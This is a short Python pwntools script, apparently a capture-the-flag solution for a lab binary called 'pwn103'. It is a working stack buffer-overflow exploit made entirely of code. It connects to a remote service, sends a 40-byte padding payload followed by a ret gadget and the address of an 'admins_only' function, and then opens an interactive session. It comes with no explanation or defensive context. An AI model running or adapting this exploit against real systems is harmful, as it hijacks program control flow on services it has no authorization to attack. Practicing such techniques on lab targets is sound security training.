from pwn import *

filename = "./pwn103"
exe = context.binary = ELF(filename)

io = remote('10.65.152.179', 9003)
# io = process(filename)

admins_only = exe.symbols['admins_only']

rop = ROP(exe)
ret_gadget = rop.find_gadget(['ret'])[0]

log.info(f"admins_only: {hex(admins_only)}")
log.info(f"Alamat Ret Gadget: {hex(ret_gadget)}")

offset = 40
payload = b"A" * offset
payload += p64(ret_gadget)  
payload += p64(admins_only)

io.sendlineafter(b"Choose the channel:", b"3")

io.sendlineafter(b"You found the vuln, right?", payload)

io.interactive()
